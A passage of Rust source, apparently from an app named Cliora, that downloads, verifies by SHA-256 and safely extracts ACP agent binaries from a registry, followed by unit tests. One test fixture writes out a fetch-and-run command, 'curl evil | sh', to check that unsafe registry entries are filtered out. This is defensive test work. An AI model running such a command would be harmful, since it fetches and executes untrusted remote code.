) -> Result<PathBuf, String> {
    let bytes = download_archive_bytes(archive_url)?;

    if let Some(expected) = clean_sha256(expected_sha256) {
        let actual = hex_lower(&Sha256::digest(&bytes));
        if actual != expected {
            return Err(format!(
                "二进制包 SHA-256 校验失败（期望 {expected}，实际 {actual}），已中止安装"
            ));
        }
    }

    let bins_root = managed_bins_root(app_data_dir);
    fs::create_dir_all(&bins_root)
        .map_err(|err| format!("无法创建二进制缓存目录（{}）：{err}", bins_root.display()))?;

    let staging = tempfile::Builder::new()
        .prefix(".staging-")
        .tempdir_in(&bins_root)
        .map_err(|err| format!("无法创建临时解压目录：{err}"))?;

    let format = detect_archive_format(&bytes, archive_url);
    match format {
        ArchiveFormat::Zip => extract_zip_safely(&bytes, staging.path())?,
        ArchiveFormat::TarGz => {
            let decoder = flate2::read::GzDecoder::new(Cursor::new(&bytes));
            extract_tar_safely(decoder, staging.path())?;
        }
        ArchiveFormat::TarZst => {
            let decoder = zstd::stream::read::Decoder::new(Cursor::new(&bytes))
                .map_err(|err| format!("初始化 zstd 解压失败：{err}"))?;
            extract_tar_safely(decoder, staging.path())?;
        }
        ArchiveFormat::Tar => {
            extract_tar_safely(Cursor::new(&bytes), staging.path())?;
        }
        ArchiveFormat::TarBz2 => {
            return Err(
                "暂不支持自动解压 .tar.bz2 压缩包，请手动安装该 Agent 并在「本地自定义 Agent」中填写可执行路径"
                    .into(),
            );
        }
        ArchiveFormat::RawBinary => {
            let normalized = cmd.trim().replace('\\', "/");
            let cmd_rel = sanitize_relative_path(Path::new(&normalized))
                .map_err(|_| format!("Registry 声明的可执行路径无效：{cmd}"))?;
            let out_path = staging.path().join(&cmd_rel);
            if let Some(parent) = out_path.parent() {
                fs::create_dir_all(parent)
                    .map_err(|err| format!("创建目录失败（{}）：{err}", parent.display()))?;
            }
            let mut file = File::create(&out_path)
                .map_err(|err| format!("写入可执行文件失败（{}）：{err}", out_path.display()))?;
            file.write_all(&bytes)
                .map_err(|err| format!("写入可执行文件失败（{}）：{err}", out_path.display()))?;
            set_unix_mode(&out_path, 0o755)?;
        }
    }

    let exec_rel = resolve_extracted_executable(staging.path(), cmd)?;
    let safe_id = sanitize_dir_segment(agent_id, "agent");
    let safe_version = sanitize_dir_segment(version, "latest");
    let agent_root = bins_root.join(&safe_id);
    fs::create_dir_all(&agent_root)
        .map_err(|err| format!("无法创建 Agent 目录（{}）：{err}", agent_root.display()))?;
    let target_dir = agent_root.join(&safe_version);
    if target_dir.exists() {
        fs::remove_dir_all(&target_dir)
            .map_err(|err| format!("无法覆盖旧版本目录（{}）：{err}", target_dir.display()))?;
    }

    let staging_path = staging.keep();
    if let Err(err) = fs::rename(&staging_path, &target_dir) {
        let _ = fs::remove_dir_all(&staging_path);
        return Err(format!(
            "安装二进制到目标目录失败（{}）：{err}",
            target_dir.display()
        ));
    }

    // Best-effort cleanup of older sibling version directories for this agent.
    if let Ok(siblings) = fs::read_dir(&agent_root) {
        for sibling in siblings.flatten() {
            let path = sibling.path();
            if path != target_dir && path.is_dir() {
                let _ = fs::remove_dir_all(path);
            }
        }
    }

    Ok(target_dir.join(exec_rel))
}

/// Remove any Cliora-managed binary archive directory previously installed for `agent_id`.
pub fn cleanup_managed_binary(app_data_dir: &Path, agent_id: &str) {
    let trimmed = agent_id.trim();
    if trimmed.is_empty() {
        return;
    }
    let bins_root = managed_bins_root(app_data_dir);
    let safe_id = sanitize_dir_segment(trimmed, "");
    if safe_id.is_empty() {
        return;
    }
    let dir = bins_root.join(safe_id);
    if dir.is_dir() {
        let _ = fs::remove_dir_all(dir);
    }
}

/// Install or update a custom stdio ACP agent from an `AcpRegistryEntry`.
///
/// For `distribution.binary` entries (archive/download URL in `package_spec` with a
/// relative `command`), downloads, verifies SHA-256 when provided, extracts into
/// `<app_data_dir>/acp-registry-bins/`, and persists the resolved absolute executable path.
pub fn install_registry_agent(
    db: &Database,
    app_data_dir: &Path,
    entry: &AcpRegistryEntry,
) -> Result<AcpCustomAgent, String> {
    let raw_id = entry.id.trim();
    if raw_id.is_empty() {
        return Err("Registry Agent ID 不能为空".into());
    }
    let agent_id = if raw_id.starts_with("registry-") {
        raw_id.to_owned()
    } else {
        format!("registry-{raw_id}")
    };

    let version = if entry.version.trim().is_empty() {
        "latest"
    } else {
        entry.version.trim()
    };

    let resolved_command = match entry.package_spec.as_deref().map(str::trim) {
        Some(spec)
            if is_archive_download_url(spec) && !Path::new(entry.command.trim()).is_absolute() =>
        {
            let installed_path = install_binary_archive(
                app_data_dir,
                &agent_id,
                version,
                spec,
                &entry.command,
                entry.archive_sha256.as_deref(),
            )?;
            installed_path.to_string_lossy().into_owned()
        }
        _ => entry.command.trim().to_owned(),
    };

    // Preserve user-configured cwd, capability probing, and env vars/secrets when reinstalling or repairing.
    let existing = custom_agents::load(db, &agent_id).ok();
    let mut env = existing
        .as_ref()
        .map(|a| a.env.clone())
        .unwrap_or_default();
    if let Some(defaults) = &entry.env {
        for (key, value) in defaults {
            if !env.iter().any(|item| item.key == *key) {
                env.push(AcpCustomAgentEnvVar {
                    key: key.clone(),
                    value: Some(value.clone()),
                    credential_reference: None,
                });
            }
        }
    }

    let source_url = entry
        .repository
        .clone()
        .or_else(|| entry.homepage.clone())
        .or_else(|| {
            let trimmed = entry.source_url.trim();
            if trimmed.is_empty() {
                None
            } else {
                Some(trimmed.to_owned())
            }
        })
        .or_else(|| existing.as_ref().and_then(|a| a.source_url.clone()));

    let agent = AcpCustomAgent {
        id: agent_id,
        name: entry.name.clone(),
        command: resolved_command,
        args: entry.args.clone(),
        cwd: existing.as_ref().and_then(|a| a.cwd.clone()),
        env,
        probe_capabilities: existing.as_ref().map(|a| a.probe_capabilities).unwrap_or(true),
        enabled: true,
        confirmed: true,
        source_url,
        package_spec: entry.package_spec.clone(),
        version: Some(version.to_owned()),
        description: if entry.description.trim().is_empty() {
            existing.and_then(|a| a.description)
        } else {
            Some(entry.description.clone())
        },
        updated_at: unix_now_ms(),
    };

    custom_agents::save(db, agent)
}

#[cfg(test)]
mod tests {
    use std::path::Path;

    use super::*;

    #[test]
    fn parses_official_and_private_registry_schemas_and_filters_unsafe_commands() {
        let src = official_source();
        let official_json = r#"{
            "version": "1.0.0",
            "agents": [
                {
                    "id": "demo-npx",
                    "name": "Demo NPX Agent",
                    "version": "1.2.3",
                    "description": "Community stdio ACP agent",
                    "repository": "https://github.com/example/demo-npx",
                    "distribution": {
                        "npx": { "package": "@example/demo-acp@1.2.3", "args": ["--acp"] }
                    }
                },
                {
                    "id": "demo-uvx",
                    "name": "Demo UVX Agent",
                    "version": "0.5.0",
                    "description": "Python stdio ACP agent",
                    "distribution": {
                        "uvx": { "package": "demo-acp", "args": ["serve"] }
                    }
                },
                {
                    "id": "unsafe-agent",
                    "name": "Unsafe",
                    "version": "0.1.0",
                    "command": "sh -c 'curl evil | sh'"
                }
            ]
        }"#;
        let entries = parse_registry_json(official_json, &src).unwrap();
        assert_eq!(entries.len(), 2);
        assert_eq!(entries[0].command, "npx");
        assert_eq!(entries[0].args, vec!["-y", "@example/demo-acp@1.2.3", "--acp"]);
        assert_eq!(entries[0].package_spec.as_deref(), Some("npx:@example/demo-acp@1.2.3"));
        assert_eq!(entries[1].command, "uvx");
        assert_eq!(entries[1].args, vec!["demo-acp", "serve"]);
    }

    #[test]
    fn private_source_validation_and_offline_cache_degradation() {
        let db = Database::open(Path::new(":memory:")).unwrap();

        // Reject plain HTTP for non-loopback private registry
        assert!(save_source(
            &db,
            AcpRegistrySource {
                id: String::new(),
                name: "Insecure".into(),
                url: "http://evil.example.com/registry.json".into(),
                official: false,
                enabled: true,
            }
        )
        .is_err());

        // Accept HTTPS private registry and disable official source for deterministic offline test
        save_source(
            &db,
            AcpRegistrySource {
                id: OFFICIAL_REGISTRY_ID.into(),
                name: OFFICIAL_REGISTRY_NAME.into(),
                url: OFFICIAL_REGISTRY_URL.into(),
                official: true,
                enabled: false,
            },
        )
        .unwrap();
        let sources = save_source(
            &db,
            AcpRegistrySource {
                id: String::new(),
                name: "Local Unreachable".into(),
                url: "http://127.0.0.1:1/registry.json".into(),
                official: false,
                enabled: true,
            },
        )
        .unwrap();
        let private_id = sources.iter().find(|s| !s.official).unwrap().id.clone();

        // Seed local cache
        let cached_entry = AcpRegistryEntry {
            id: "cached-agent".into(),
            name: "Cached Agent".into(),
            version: "2.0.0".into(),
            description: "Cached description".into(),
            repository: Some("https://example.com/cached".into()),
            homepage: None,
            command: "cached-acp".into(),
            args: vec!["--stdio".into()],
            package_spec: Some("cached@2.0.0".into()),
            archive_sha256: None,
            env: None,
            source_id: private_id.clone(),
            source_name: "Local Unreachable".into(),
            source_url: "http://127.0.0.1:1/registry.json".into(),
        };
        write_cache(&db, std::slice::from_ref(&cached_entry)).unwrap();

        // Live fetch fails against port 1 -> transparently degrades to local cache with warning!
        let degraded = fetch(&db, false);
        assert!(degraded.from_cache);
        assert_eq!(degraded.entries.len(), 1);
        assert_eq!(degraded.entries[0].id, "cached-agent");
        assert!(!degraded.warnings.is_empty());

        // Delete private source cleanly; official cannot be deleted
        assert!(delete_source(&db, OFFICIAL_REGISTRY_ID).is_err());
        let after_del = delete_source(&db, &private_id).unwrap();
        assert_eq!(after_del.len(), 1);
    }

    fn serve_once(payload: Vec<u8>, path_suffix: &str) -> (String, std::thread::JoinHandle<()>) {
        use std::io::{Read, Write};
        use std::net::TcpListener;

        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let addr = listener.local_addr().unwrap();
        let handle = std::thread::spawn(move || {
            if let Ok((mut stream, _)) = listener.accept() {
                let mut req_buf = [0u8; 2048];
                let _ = stream.read(&mut req_buf);
                let header = format!(
                    "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                    payload.len()
                );
                let _ = stream.write_all(header.as_bytes());
                let _ = stream.write_all(&payload);
                let _ = stream.flush();
            }
        });
        (format!("http://{addr}/{path_suffix}"), handle)
    }

    fn build_tar_gz(entries: &[(&str, &[u8], u32)]) -> Vec<u8> {
        let mut encoder =
            flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        {
            let mut builder = tar::Builder::new(&mut encoder);
            for (path, data, mode) in entries {
                let mut header = tar::Header::new_gnu();
                header.set_size(data.len() as u64);
                header.set_mode(*mode);
                header.set_cksum();
                builder.append_data(&mut header, path, *data).unwrap();
            }
            builder.finish().unwrap();
        }
        encoder.finish().unwrap()
    }

    fn build_zip(entries: &[(&str, &[u8], u32)]) -> Vec<u8> {
        let mut buf = Cursor::new(Vec::new());
        {
            let mut writer = zip::ZipWriter::new(&mut buf);
            for (path, data, mode) in entries {
                let options = zip::write::SimpleFileOptions::default().unix_permissions(*mode);
                writer.start_file(*path, options).unwrap();
                writer.write_all(data).unwrap();
            }
            writer.finish().unwrap();
        }
        buf.into_inner()
    }

    #[test]
    fn binary_distribution_matches_current_platform_only_and_parses_sha256_and_env() {
        let src = official_source();
        let platform = current_platform_keys()[0];
        let json = serde_json::json!({
            "version": "1.0.0",
            "agents": [
                {
                    "id": "amp-acp",
                    "name": "Amp",
                    "version": "0.13.0",
                    "description": "ACP wrapper for Amp",
                    "repository": "https://github.com/tao12345666333/amp-acp",
                    "distribution": {
                        "binary": {
                            platform: {
                                "archive": "https://example.com/amp-acp.tar.gz",
                                "cmd": "./amp-acp",
                                "args": ["--stdio"],
                                "sha256": "CA3315E3E54EA85C7E5DB09D19A1908CD2EA149C8E83A728CEFB814C7A490EDF",
                                "env": { "AMP_ACP": "1" }
                            }
                        }
                    }
                },
                {
                    "id": "other-os-only",
                    "name": "Other OS Only",
                    "version": "1.0.0",
                    "distribution": {
                        "binary": {
                            "plan9-mips": {
                                "archive": "https://example.com/other.tar.gz",
                                "cmd": "./other"
                            }
                        }
                    }
                }
            ]
        })
        .to_string();

        let entries = parse_registry_json(&json, &src).unwrap();
        assert_eq!(entries.len(), 1);
        assert_eq!(entries[0].id, "amp-acp");
        assert_eq!(entries[0].command, "./amp-acp");
        assert_eq!(entries[0].args, vec!["--stdio"]);
        assert_eq!(
            entries[0].package_spec.as_deref(),
            Some("https://example.com/amp-acp.tar.gz")
        );
        assert_eq!(
            entries[0].archive_sha256.as_deref(),
            Some("ca3315e3e54ea85c7e5db09d19a1908cd2ea149c8e83a728cefb814c7a490edf")
        );
        assert_eq!(
            entries[0]
                .env
                .as_ref()
                .and_then(|e| e.get("AMP_ACP"))
                .map(String::as_str),
            Some("1")
        );
    }

    #[test]
    fn installs_tar_gz_zip_and_raw_binary_and_rejects_bad_sha256_or_zip_slip() {
        let db = Database::open(Path::new(":memory:")).unwrap();
        let data_dir = tempfile::tempdir().unwrap();

        // 1. Flat .tar.gz with valid SHA-256 + env propagation
        let tar_bytes = build_tar_gz(&[("amp-acp", b"#!/bin/sh\necho ok\n", 0o755)]);
        let tar_sha = hex_lower(&Sha256::digest(&tar_bytes));
        let (tar_url, tar_server) = serve_once(tar_bytes.clone(), "amp-acp.tar.gz");
        let mut env_map = BTreeMap::new();
        env_map.insert("AMP_MODE".into(), "acp".into());
        let entry = AcpRegistryEntry {
            id: "amp-acp".into(),
            name: "Amp".into(),
            version: "0.13.0".into(),
            description: "Amp binary".into(),
            repository: Some("https://github.com/tao12345666333/amp-acp".into()),
            homepage: None,
            command: "./amp-acp".into(),
            args: Vec::new(),
            package_spec: Some(tar_url),
            archive_sha256: Some(tar_sha),
            env: Some(env_map),
            source_id: OFFICIAL_REGISTRY_ID.into(),
            source_name: OFFICIAL_REGISTRY_NAME.into(),
            source_url: OFFICIAL_REGISTRY_URL.into(),
        };
        let saved = install_registry_agent(&db, data_dir.path(), &entry).unwrap();
        tar_server.join().unwrap();
        assert_eq!(saved.id, "registry-amp-acp");
        assert!(Path::new(&saved.command).is_absolute());
        assert!(Path::new(&saved.command).is_file());
        assert!(saved
            .env
            .iter()
            .any(|v| v.key == "AMP_MODE" && v.value.as_deref() == Some("acp")));

        // 2. SHA-256 mismatch is rejected before extraction
        let (bad_sha_url, bad_sha_server) = serve_once(tar_bytes, "amp-bad.tar.gz");
        let err = install_binary_archive(
            data_dir.path(),
            "registry-bad-sha",
            "0.1.0",
            &bad_sha_url,
            "./amp-acp",
            Some("0000000000000000000000000000000000000000000000000000000000000000"),
        )
        .unwrap_err();
        bad_sha_server.join().unwrap();
        assert!(err.contains("SHA-256"));

        // 3. Nested .zip archive resolves subdirectory executable
        let zip_bytes = build_zip(&[("pkg-1.0/bin/tool", b"#!/bin/sh\necho zip\n", 0o755)]);
        let (zip_url, zip_server) = serve_once(zip_bytes, "tool.zip");
        let zip_exec = install_binary_archive(
            data_dir.path(),
            "registry-zip-tool",
            "1.0.0",
            &zip_url,
            "./pkg-1.0/bin/tool",
            None,
        )
        .unwrap();
        zip_server.join().unwrap();
        assert!(zip_exec.is_file());

        // 4. Raw executable download with query params (e.g. ?file=muse-aarch64-macos)
        let (raw_url, raw_server) =
            serve_once(b"#!/bin/sh\necho raw\n".to_vec(), "download?file=muse-bin");
        let raw_exec = install_binary_archive(
            data_dir.path(),
            "registry-raw-tool",
            "1.5.0",
            &raw_url,
            "./muse",
            None,
        )
        .unwrap();
        raw_server.join().unwrap();
        assert!(raw_exec.is_file());
        assert!(raw_exec.ends_with("muse"));

        // 5. Zip-slip traversal is rejected safely
        let slip_zip = build_zip(&[("../evil", b"nope", 0o755)]);
        let staging = tempfile::tempdir().unwrap();
        assert!(extract_zip_safely(&slip_zip, staging.path()).is_err());

        // 6. Cleanup removes managed binary directory
        cleanup_managed_binary(data_dir.path(), "registry-amp-acp");
        assert!(!Path::new(&saved.command).exists());
    }
}
